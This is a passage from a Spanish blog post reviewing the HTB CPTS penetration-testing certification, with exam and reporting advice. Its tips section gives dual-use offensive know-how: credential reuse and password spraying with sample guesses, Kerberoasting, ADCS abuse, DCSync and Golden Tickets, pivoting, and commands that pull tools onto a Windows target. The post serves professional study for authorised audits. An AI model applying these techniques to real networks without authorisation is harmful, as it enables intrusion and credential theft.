- Que seguía la plantilla oficial y no faltaba ninguna sección.
- Que todos los hallazgos tenían descripción, impacto, evidencia y remediación.
- Que las capturas se leían y estaban asociadas a un hallazgo concreto.
- Que las flags estaban debidamente registradas y las evidencias incluidas en el informe.
- Que el PDF final se abría correctamente y tenía un tamaño y nombre razonables.
- Que el envío se había completado y que conservaba una copia local del informe y de todas las evidencias.

Es importante respetar el plazo: si el informe no se sube dentro de los diez días, el voucher caduca y no hay segundo intento. También conviene conservar la instantánea de la máquina virtual y las evidencias hasta conocer el resultado, por si hace falta revisar algo.

## **Valoración global de la certificación**

### **Puntos fuertes**

- **Calidad de la formación.** El itinerario está muy bien construido, es profundo y práctico, y cubre un espectro enorme de técnicas y metodologías.
- **Realismo del examen.** El escenario empresarial, con Active Directory, relaciones de confianza y varias subredes, se parece mucho a una auditoría interna real.
- **Profundidad técnica.** El CPTS no se queda en lo básico: obliga a entender cómo funcionan los protocolos, cómo se encadenan permisos y cómo pasar de un hallazgo aparentemente menor a un compromiso significativo.
- **Enfoque en metodología.** Más allá de las herramientas, se evalúa la capacidad de organizar el trabajo, documentar y comunicar.
- **Exigencia en el informe.** Que el informe sea un requisito real y no un complemento simbólico eleva mucho el valor de la certificación.
- **Sin caducidad.** La certificación no expira.

### **Aspectos mejorables**

- **Profundidad en relaciones de confianza entre dominios de Active Directory.** Es el punto que más eché en falta durante la formación. El temario cubre muy bien AD, pero las técnicas asociadas a *domain trusts* podrían tener más peso o más laboratorios guiados.
- **Evolución del modelo de precios.** El cambio sustancial de precios de HTB Academy desde octubre hace que la planificación económica sea más complicada; conviene revisar la página de facturación antes de comprar cualquier acceso.
- **Densidad del itinerario.** Algunos módulos son muy extensos y el formato es fundamentalmente textual más laboratorio, por lo que conviene complementarlos con práctica en máquinas para no perder motivación.

### **Aplicabilidad en el ámbito profesional**

Los conocimientos adquiridos son directamente trasladables a una auditoría real:

- Enumeración de servicios y aplicaciones con una metodología ordenada.
- Explotación de Active Directory y comprensión de permisos, ACLs, Kerberos y relaciones de confianza.
- Movimiento lateral y pivoting entre redes.
- Escalada de privilegios en Windows y Linux.
- Gestión de evidencias, documentación de hallazgos y redacción de informes con impacto y remediación.
- Comunicación de riesgos a audiencias técnicas y no técnicas.

La certificación no convierte automáticamente en un experto en todas las áreas del pentesting, pero sí te obliga a consolidar una base muy completa y a demostrar que puedes trabajar con orden bajo presión. En mi caso, ha cambiado la forma en la que afronto una auditoría: enumerar con más calma, documentar desde el principio y entender cada hallazgo en términos de impacto para el cliente. No es casualidad que HTB insista también en las habilidades de comunicación, el trabajo en equipo, la redacción, la inteligencia emocional y los buenos hábitos éticos: son parte del trabajo de un pentester y se entrenan a lo largo del itinerario.

### **¿Merece la pena obtener el CPTS?**

Sí. Es una certificación **muy exigente**, pero merece totalmente la pena por la cantidad y calidad del contenido, y por lo que te obliga a crecer como profesional. No es una certificación para coleccionar insignias ni para presentarse sin preparación: exige constancia, práctica y capacidad de aguantar momentos de bloqueo.

Personalmente creo que se puede preparar en un año, aunque el tiempo real depende de los conocimientos previos, de la disponibilidad y de la constancia de cada persona. No recomiendo centrarse exclusivamente en completar los módulos: hay que asimilar los conceptos, afianzarlos y practicarlos en escenarios distintos a los del curso.

Si buscas una certificación integral, centrada en pentesting externo e interno, Active Directory y reporting, el CPTS es una elección excelente.

## **Recomendaciones y consejos técnicos para futuros candidatos**

Esta sección recoge los consejos técnicos que me habría gustado leer antes de empezar. Son técnicas generales, aplicables a laboratorios y a auditorías autorizadas, y no revelan nada del escenario concreto del examen.

### **Antes de empezar**

- **Completa el itinerario con paciencia.** No tengas prisa por llegar al examen; si necesitas más tiempo para repasar antes de presentarte, tómatelo.
- **Haz los Skill Assessments sin ayuda.** El objetivo no es puntuar, sino descubrir si sabes resolver un problema cuando no hay manual de instrucciones.
- **Repite *Attacking Enterprise Networks* a ciegas.** Es la mejor simulación del examen que ofrece la plataforma.
- **Practica la escritura de informes desde el principio.** Documentar cada laboratorio como si fuera para un cliente te ahorrará mucho tiempo después.
- **Prepárate para estar bloqueado.** Testear cosas sin orden no suele ayudar; descansar, revisar apuntes y volver con otra perspectiva sí.

### **La famosa Flag 8: cómo afrontar una cadena larga de enumeración**

En mi caso, la **Flag 8** fue la más complicada del examen. No voy a describir el escenario ni la secuencia concreta, pero sí puedo compartir el enfoque que me habría ahorrado tiempo y las técnicas que conviene dominar para este tipo de cadenas.

¿Por qué es tan desafiante? Porque no se resuelve con una vulnerabilidad aislada, sino que exige **revaluar el dominio a medida que consigues nuevas cuentas**. Una credencial nueva puede:

- Darte acceso a un recurso compartido diferente.
- Mostrarte nuevos permisos sobre objetos de Active Directory.
- Habilitar el acceso mediante WinRM o RDP a otro equipo.
- Abrir una ruta nueva en BloodHound.
- Hacer viable una técnica que antes no lo era.

La idea clave es que **cada nueva identidad es un nuevo punto de partida**. No se puede dar por terminada la enumeración solo porque ya se hizo una vez. Este es el tipo de proceso que me ayudó a avanzar:

1. **Mantén un cuaderno de estado.** Resume en una tabla cada identidad obtenida, sus credenciales o hashes, sus grupos, sus sesiones, sus accesos y los permisos que tiene. Cuando llevas varios días, esa tabla vale oro.
2. **Re-enumera con cada nueva identidad.** Vuelve a lanzar [BloodHound](https://github.com/SpecterOps/BloodHound) (SharpHound o `bloodhound-python`) con las nuevas credenciales, marca las cuentas como comprometidas y compara el grafo con el anterior. Revisa las aristas de control de objetos: `GenericAll`, `GenericWrite`, `WriteDacl`, `WriteOwner`, `ForceChangePassword`, `AddMember`, `AddSelf`, `AllExtendedRights` o `DCSync`, entre otras. Herramientas como [BloodyAD](https://github.com/CravateRouge/bloodyAD) o [PowerView](https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/PowerView.ps1) te ayudan a pasar del grafo a la acción.
3. **Reutiliza credenciales y hashes.** Prueba cada credencial en otros equipos mediante SMB, WinRM, RDP, LDAP o MSSQL con [NetExec](https://github.com/Pennyw0rth/NetExec). Comprueba si el usuario es administrador local en otros hosts, si hay reutilización de contraseñas o si su hash NTLM permite *Pass-the-Hash*. Antes de hacer *password spraying*, consulta la política de contraseñas.
4. **Revisa recursos compartidos y SYSVOL.** Busca scripts, configuraciones, copias de seguridad, documentación de TI o credenciales en recursos compartidos. `NetExec` con `--shares` y `--spider`, o `smbclient`, suelen ser suficientes para empezar; no te limites a mirar los nombres de los recursos.
5. **Explora Kerberos y ADCS.** Revisa si hay cuentas vulnerables a Kerberoasting o AS-REPRoast, si existen delegaciones configuradas y si hay plantillas de certificados mal configuradas. [Certipy](https://github.com/ly4k/Certipy) o `Certify` y [Rubeus](https://github.com/GhostPack/Rubeus) son las herramientas habituales para enumerar y explotar estos escenarios.
6. **No olvides las relaciones de confianza.** Cuando hayas comprometido el dominio principal, enumera los dominios con los que existe confianza, los usuarios y grupos externos y las implicaciones que tiene para el movimiento lateral. Las relaciones de confianza pueden convertir un dominio aparentemente cerrado en una nueva red por explorar.
7. **Pivota y vuelve a enumerar.** Si accedes a una subred nueva, vuelve a empezar: descubre hosts, servicios y credenciales desde esa nueva posición. [Ligolo-ng](https://github.com/nicocha30/ligolo-ng) simplifica mucho este paso.
8. **Prueba lo simple antes de complicarte.** Cuentas inactivas, contraseñas en descripciones (de los usuarios eliminados también), scripts de inicio de sesión, credenciales en archivos de configuración, usuarios con preautenticación deshabilitada o contraseñas débiles son hallazgos frecuentes que a veces pasan desapercibidos.
9. **Ten siempre una alternativa.** Si `net rpc` no te deja añadir un usuario a un grupo, prueba con BloodyAD, que usa LDAP en lugar de SAMR. Si `Certipy` no te muestra algo, prueba `Certify` desde Windows. Si un comando de Impacket falla, prueba la alternativa de NetExec o PowerView. Durante el examen, esta flexibilidad puede salvarte en más de una ocasión.
10. **Usa descansos y timeboxing.** Si llevas mucho tiempo bloqueado, sal a caminar, revisa tus apuntes sin probar nada y vuelve con otra perspectiva. A veces la solución está más cerca de lo que parece y el problema es la inercia mental.
11. **Documenta la cadena mientras avanzas.** Cada credencial, cada permiso y cada hallazgo deben quedar reflejados con su evidencia. En una cadena larga es fácil olvidar qué paso te llevó a qué resultado. Recuerda que las credenciales, los hashes y cualquier otro secreto deben aparecer debidamente censurados (REDACTED) en el informe, tanto en el texto como en las capturas de pantalla, preservando la información necesaria para comprender y reproducir los hallazgos.

Herramientas que merece la pena dominar para este tipo de cadena: [**NetExec**](https://github.com/Pennyw0rth/NetExec), [**BloodHound**](https://github.com/specterops/bloodhound), [**PowerView**](https://github.com/PowerShellMafia/PowerSploit/tree/master/Recon), [**Rubeus**](https://github.com/ghostpack/rubeus), [Mimikatz](https://github.com/gentilkiwi/mimikatz), [LaZagne](https://github.com/AlessandroZ/LaZagne), [**Certipy**](https://github.com/ly4k/Certipy) o [**Certify**](https://github.com/GhostPack/Certify), [**Impacket**](https://github.com/fortra/impacket) y [**BloodyAD**](https://github.com/CravateRouge/bloodyAD). No es necesario saber todas en profundidad, pero sí entender qué aporta cada una y cuándo merece la pena cambiar de herramienta.

### **Active Directory y reutilización de credenciales**

Active Directory es el centro del CPTS. Algunas ideas que me ayudaron:

- **Comprueba la reutilización de credenciales.** Cuando encuentres una contraseña, pruébala en otros equipos del entorno, en recursos compartidos y en servicios expuestos. La mala higiene de contraseñas es habitual en muchas organizaciones, y los ataques de *password spraying* aprovechan precisamente cuentas con contraseñas débiles o reutilizadas.
- **Ten presentes las contraseñas por defecto o débiles.** La propia Academia utiliza `Welcome1` como ejemplo en sus módulos de contraseñas. No se trata de memorizar una contraseña concreta, sino de incorporar a tu metodología la comprobación de credenciales débiles y por defecto, siempre respetando la política de bloqueo del dominio.
- **Prueba variaciones de contraseñas conocidas.** Si encuentras contraseñas como `Summer2023`, puede merecer la pena probar `Summer2024`, `Summer2025`, `Summer2023!` o variaciones similares.
- **Aprende a leer BloodHound.** Generar el grafo es fácil; lo importante es interpretar quién tiene control sobre qué, qué caminos llevan a grupos privilegiados y qué permisos pueden convertirse en una escalada.
- **Vuelca hashes locales y, cuando proceda, del dominio.** Con Administrador local en un host, revisa los hashes locales y las sesiones. Cuando tengas derechos de replicación o control del DC, DCSync te permitirá extraer hashes de cuentas del dominio, incluido `krbtgt`, lo que a su vez puede habilitar ataques como el Golden Ticket. Entiende bien cuándo aplica cada técnica y qué consecuencias tiene.
- **Automatiza, pero no a ciegas.** Herramientas como NetExec o Impacket ahorran mucho tiempo, pero conviene entender qué peticiones hacen y cómo interpretar sus resultados.

### **Enumeración web y fuzzing**

- **Usa al menos dos herramientas de fuzzing.** Me ha pasado en algunas máquinas de HTB, que `ffuf` no me daba resultados y [Gobuster](https://github.com/OJ/gobuster) sí, y viceversa. Ten siempre a mano `ffuf`, `gobuster` y `wfuzz`, y prueba configuraciones distintas.
- **Elige bien el diccionario.** El diccionario puede ser la diferencia entre encontrar un punto de entrada y quedarte atascado. Algunos de los que uso con más frecuencia:

| Objetivo | Diccionario(s) | Origen |
|---|---|---|
| Directorios y subdirectorios web | `directory-list-2.3-small.txt` | [SecLists](https://github.com/danielmiessler/SecLists) |
| Extensiones y tipos de contenido | `web-extensions.txt`, `web-all-content-types.txt` | [SecLists](https://github.com/danielmiessler/SecLists) |
| Subdominios | `subdomains-top1million-5000.txt` | [SecLists](https://github.com/danielmiessler/SecLists) |
| Parámetros | `burp-parameter-names.txt` | [SecLists](https://github.com/danielmiessler/SecLists) |
| Parámetros vulnerables a LFI | `LFI-Jhadix.txt` | [SecLists](https://github.com/danielmiessler/SecLists) |
| Usuarios válidos | `xato-net-10-million-usernames.txt`, `top-usernames-shortlist.txt` | [SecLists](https://github.com/danielmiessler/SecLists) |
| Contraseñas comunes y fuerza bruta FTP | `2020-200_most_used_passwords.txt`, `2023-200_most_used_passwords.txt` | [ctf-wordlist](https://github.com/IMBROps/ctf-wordlist) / [SecLists](https://github.com/danielmiessler/SecLists) |
| Directorios raíz web para LFI | `default-web-root-directory-linux.txt`, `default-web-root-directory-windows.txt` | [SecLists](https://github.com/danielmiessler/SecLists) |
| Archivos de configuración y logs para LFI | `LFI-WordList-Linux.txt`, `LFI-WordList-Windows.txt` | [DragonJAR Security Wordlist](https://github.com/DragonJAR/Security-Wordlist) |
| Extensiones permitidas en subidas | `extensions.lst`, extensiones ASP/PHP y `web-extensions.txt` | [PayloadsAllTheThings](https://github.com/swisskyrepo/payloadsallthethings) / [SecLists](https://github.com/danielmiessler/SecLists) |
| CGI en Tomcat y Shellshock | `common.txt`, `small.txt` con extensiones `.bat`, `.cmd`, `.cgi` | [dirb](https://github.com/drtychai/wordlists) / [SecLists](https://github.com/danielmiessler/SecLists) |
| Joomla | `http_default_pass.txt` | [Metasploit Framework](https://github.com/rapid7/metasploit-framework) |

- **Busca exploits tanto en `searchsploit` como en Internet.** A veces tienes que buscar manualmente en GitHub, foros, avisos del fabricante o Exploit-DB; `searchsploit` no siempre muestra todo lo que está disponible.
- **Si encuentras un software concreto, investiga su versión y su historial.** Los exploits públicos no siempre coinciden con la versión exacta, pero suelen dar pistas sobre la superficie de ataque.
- **Amplía según el tipo de aplicación.** El módulo de [File Upload Attacks](https://academy.hackthebox.com/app/module/136) y el de *Attacking Common Applications* son buenas referencias para completar los diccionarios de subida de archivos, CGI o paneles de administración.
- **Para IIS Tilde Enumeration**, puedes generar una lista personalizada a partir de los diccionarios locales con el siguiente comando: `egrep -r ^transf /usr/share/wordlists/* | sed 's/^[^:]*://' > list.txt`
- **Analiza las respuestas y evita los falsos positivos.** Mira el código de estado, el tamaño, el número de palabras, las redirecciones y el tiempo de respuesta. Un fuzzing masivo sin análisis puede llevarte a ignorar el hallazgo que importa.

### **Pivoting, shells y transferencia de archivos**

- **Domina Ligolo-ng.** Es, en mi opinión, la herramienta que más simplifica el pivoting en el examen. Su enfoque de interfaz TUN evita muchas de las complicaciones de los proxies SOCKS y permite usar `nmap` y otras herramientas con mucha menos fricción.
- **Chisel como alternativa.** No está de más conocer [Chisel](https://github.com/jpillora/chisel) para escenarios donde Ligolo no encaje o para hacer un túnel puntual.
- **Dibuja la topología.** Saber qué interfaces tiene cada host, qué redes hay detrás y por dónde puedes llegar te ahorrará muchos intentos. Antes de lanzar herramientas contra una nueva red, comprueba la conectividad.
- **Ten una carpeta `utils`.** Yo usaba una carpeta compartida por SMB con `impacket-smbserver`. Es la forma más cómoda de tener tus herramientas y archivos a mano en un sistema Windows.
- **Aprende a transferir archivos de varias formas.** Con `evil-winrm` puedes usar `upload` y `download`; con un servidor HTTP en tu Kali (`python3 -m http.server 8080`) puedes descargar en Windows con `Invoke-WebRequest -Uri http://<TU-IP>:8080/herramienta -OutFile C:\temp\herramienta.exe` o en Linux con `wget`/`curl`. También puedes usar `certutil` o una carpeta compartida por RDP usando `xfreerdp` con `/drive:utils,/ruta/a/utils`.
- **Estabiliza las shells y prepara atajos.** Ten a mano una pequeña guía de estabilización de TTY, creación de *reverse shells* y parámetros de web shells. En el examen no quieres perder tiempo recordando la sintaxis exacta.

### **Documentación, automatización y reporte**

- **Registra la terminal desde el principio.** Tener el historial de comandos y salidas en un archivo te ayuda a reconstruir la evidencia y a documentar el informe.
- **Automatiza lo repetitivo.** Scripts para fuzzing, enumeración de sesiones nulas, extracción de información de servicios o generación de capturas pueden ahorrar tiempo, siempre que entiendas qué hacen y revises sus resultados.
- **Prepara textos de remediación para los hallazgos más habituales.** Password spraying, Kerberoasting, AS-REPRoast, Golden Ticket, contraseñas débiles o exposición de servicios son ejemplos sobre los que puedes tener ya un borrador de remediación y adaptarlo a cada contexto.
- **El informe se escribe durante el examen, no después.** Si dejas 200 páginas para el final, es muy probable que no te dé tiempo a hacerlo con la calidad exigida.
- **Revisa el informe con los ojos del evaluador.** Comprueba que cada hallazgo tiene evidencia, impacto, severidad y remediación, que la narrativa de la cadena se entiende y que el documento cumple la plantilla oficial.
- **Cuida la presentación.** Capturas legibles, nombres coherentes, índice actualizado, sin faltas graves y con una extensión razonable. El informe también demuestra cómo trabajas.

## **Después del examen**

### **Periodo de espera**

Entregué el informe el **12 de diciembre de 2026** y recibí el resultado el **23 de diciembre**. Fueron once días naturales de espera. La documentación oficial habla de hasta **20 días hábiles**, así que un margen mayor de espera es perfectamente normal.

Durante la espera no hay mucho más que hacer que descansar, desconectar y evitar releer el informe compulsivamente buscando errores. Si es posible, es un buen momento para retomar otras tareas o aficiones que hayas dejado de lado durante la preparación. La certificación no depende de que te preocupes más, y llegar al resultado con la cabeza fresca se agradece.

### **Recepción del resultado**

El **23 de diciembre de 2026** recibí la confirmación: **APROBADO**, con una puntuación de **100/100**. La insignia digital y el certificado quedaron disponibles en mi perfil de HTB Academy, con fecha de obtención del 23 de diciembre de 2026.

Puedes consultar la insignia pública en este [enlace a HTB Academy](https://academy.hackthebox.com/achievement/badge/06807c12-ff21-11f1-8591-0affe7dfeb45).

![Certificado HTB Certified Penetration Testing Specialist](/assets/img/CPTS.png)

Si el resultado es negativo, no hay que tirar por la borda todo el trabajo. HTB proporciona **feedback** a través de la pestaña *History* de la página del examen, y el voucher incluye un **segundo intento**: tras recibir la retroalimentación, tienes un plazo de **14 días** para comenzar el retake, que vuelve a durar **10 días** con acceso al laboratorio. Ese feedback es muy valioso para corregir los puntos débiles del informe o de la metodología.

## **Conclusiones y próximos objetivos**

El CPTS ha sido una de las experiencias más exigentes y enriquecedoras de mi trayectoria. No es solo una certificación: es un proceso que te obliga a ordenar la metodología, entender por qué funciona cada técnica, documentar con rigor y comunicar riesgos como lo haría un profesional.

Me quedo con varias ideas:

- **La importancia de la constancia frente a la prisa.** El examen se prepara a fuego lento.
- **El valor de la enumeración.** La mayor parte de los bloqueos se resuelven volviendo a preguntar al entorno con calma y con nuevas credenciales.
- **La documentación como parte del pentesting.** Un buen trabajo técnico sin un buen informe no llega al cliente, y el CPTS te obliga a interiorizarlo.
- **La necesidad de tener varias opciones.** No depender de una herramienta o de una aproximación concreta es una de las enseñanzas más útiles para el examen y para el trabajo real.

Si volviera a hacerlo, dedicaría aún más tiempo a practicar cadenas de Active Directory y pivoting antes del examen, y dejaría todavía más margen para revisar el informe. Pero repetiría sin duda la preparación en Word, la estructura de apuntes y la disciplina de documentar desde el primer día.

Si estás preparando el CPTS, te deseo mucha suerte. Ten paciencia, trabaja con calma, cuida tus apuntes y no pierdas de vista que el objetivo no es aprobar un examen, sino aprender a hacer pentesting de verdad.

## **Referencias y lecturas recomendadas**

- [Página oficial de la certificación HTB Certified Penetration Testing Specialist](https://academy.hackthebox.com/preview/certifications/htb-certified-penetration-testing-specialist)
- [Examen CPTS en HTB Academy](https://academy.hackthebox.com/app/exams/3)
- [Penetration Tester Job Role Path](https://academy.hackthebox.com/app/paths/16/path-progress)
- [Máquinas HTB del track CPTS](https://app.hackthebox.com/tracks/76)
- [Facturación y precios de HTB Academy](https://academy.hackthebox.com/app/billing)
- [Análisis del nuevo modelo de precios de HTB Academy](https://www.hackthebox.com/blog/new-academy-pricing)
- [Review de HTB CPTS de Deep Hacking](https://blog.deephacking.tech/es/posts/htb-cpts-review/)
- [HTB's Certified Penetration Testing Specialist (CPTS) Review - InfoSec Write-ups](https://infosecwriteups.com/htbs-certified-penetration-testing-specialist-cpts-review-b75a7b13bf61)
- [Aprobando el CPTS a la primera - El Sabueso de Linux](https://sabuesolinux.substack.com/p/aprobando-el-cpts-a-la-primera)
- [I Passed HTB CPTS: My Journey, Exam Experience, and Honest Review - KoalaSec](https://koalasec.hashnode.dev/i-passed-htb-cpts-my-journey-exam-experience-and-honest-review)
- [Hilo de Reddit: Passed CPTS experience advice](https://www.reddit.com/r/hackthebox/comments/1ss8sjn/passed_cpts_experience_advice/)
